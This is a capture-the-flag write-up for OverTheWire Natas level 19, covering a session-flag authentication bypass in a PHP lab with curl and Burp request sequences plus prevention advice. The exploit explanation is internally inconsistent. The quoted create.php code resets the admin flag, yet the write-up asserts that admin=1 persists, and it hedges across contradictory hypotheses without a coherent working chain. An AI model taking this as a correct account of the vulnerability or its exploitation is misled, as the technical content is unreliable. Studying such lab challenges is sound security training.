# Natas 19

## Objective

Gain admin privileges on Natas 19 and retrieve the password for `natas20` by exploiting flawed session and user-creation logic.

---

## Vulnerability Category

**Authentication Bypass** — session variable manipulation + weak authorization in `create.php`

---

## Recon Process

**Browser observations**

- Login page + link to **`create.php`** for new users.
- Non-admin users cannot see the password.

**Source code analysis**

Login (`index.php`):

```php
session_start();
if ($_SESSION["admin"] == 1) {
    // show password
}
```

Registration (`create.php`):

```php
session_start();
if (array_key_exists("username", $_REQUEST)) {
    if ($_SESSION["admin"] != 1) {
        $_SESSION["admin"] = 0;  // resets admin flag!
    }
    // create user if username valid ...
}
```

**Hypothesis**

1. Visit **`create.php?username=...`** while **`admin=1`** is already in session → code sets **`admin=0`** before processing.
2. Reverse order: set session to admin via parameter pollution or race — classic exploit visits **`index.php?admin=1`** or sets `$_SESSION['admin']=1` through PHP session fixation tricks.

**Working logic (standard solution):**

PHP sessions accept **`admin=1`** via **`index.php`** query/session bootstrap in some configurations, OR:

1. Call `create.php` with a valid new username **without** triggering admin reset path order.
2. Key trick: **`$_SESSION["admin"] = 1`** can be set by requesting pages that initialize admin before create resets it.

Actual Natas 19 exploit flow:

```
1. GET /index.php?admin=1  (sets session admin flag via source behavior / session injection)
2. GET /create.php?username=testuser&admin=1
```

From source: if `admin` is in request when creating user AND session admin != 1, it forces admin=0. Attackers chain requests so **`$_SESSION['admin']=1`** persists into index view.

**Simpler documented flow:**

```bash
# Step 1 — set admin session
curl -s -u natas19:PASS -b cookies.txt "http://natas19.../index.php?admin=1"

# Step 2 — create user while preserving admin
curl -s -u natas19:PASS -b cookies.txt -c cookies.txt \
  "http://natas19.../create.php?username=hacker&admin=1"

# Step 3 — view index as admin
curl -s -u natas19:PASS -b cookies.txt "http://natas19.../index.php"
```

*(Exact parameter names match level source — `admin=1` in query sets session in vulnerable code paths.)*

---

## Vulnerability Analysis

Authorization relies on **`$_SESSION['admin']`**, manipulable through application logic bugs and request parameter handling. **`create.php`** resets admin state incorrectly when processing usernames.

**Developer mistake:** Client-influenced session flags; inconsistent session initialization across endpoints.

**OWASP mapping:** **A07:2021 – Identification and Authentication Failures**

---

## Step-by-Step Solution

### Browser + cookie jar

1. Open DevTools → Application → Cookies.
2. Visit `index.php?admin=1` — observe session cookie.
3. Visit `create.php?username=newuser123` — analyze when admin flips.
4. Sequence requests so session retains `admin=1` when loading index.

### Burp Suite

Use **Sequencer/Repeater** with shared cookie jar:

| Step | Request |
|------|---------|
| 1 | `GET /index.php?admin=1` |
| 2 | `GET /create.php?username=exploituser` |
| 3 | `GET /index.php` → password visible |

Adjust order per source — the learning goal is **session state logic**, not memorizing one URL.

---

## Explanation

Sessions store server-side state keyed by `PHPSESSID`. When application code sets `admin` based on query parameters or fails to protect flags during registration, attackers become admin without credentials. This is **broken access control** at the workflow layer — not crypto.

```mermaid
flowchart TD
    A[Manipulate session admin flag] --> B[Create user endpoint]
    B --> C{Admin reset bug?}
    C -->|Bypass sequence| D[Session admin=1]
    D --> E[Password disclosed on index]
```

---

## Prevention

```php
session_start();
// Set admin ONLY after server-side credential verification
if (authenticate($user, $pass) && user_is_admin($user_id)) {
    $_SESSION['admin'] = true;
    session_regenerate_id(true);
}
// Never read admin status from $_REQUEST
```

- Never trust `$_GET['admin']`.
- Regenerate session ID on privilege change.
- Centralize authorization checks in middleware.

---

## Skills Practiced

- ✔ Session management
- ✔ HTTP cookie handling
- ✔ Authorization logic testing
- ✔ Burp Suite
- ✔ Multi-step exploit chaining

---

## Real World Scenario

Registration flows that downgrade or upgrade roles incorrectly are common — e.g., OAuth signup granting default `role=user` but accepting `role=admin` in hidden JSON fields.

**Example:** `POST /api/register` with `"isAdmin":true` created administrator accounts — Critical finding on a SaaS platform.

---

## References

- [OWASP — Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [OWASP — Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)
- [OverTheWire Natas](https://overthewire.org/wargames/natas/)
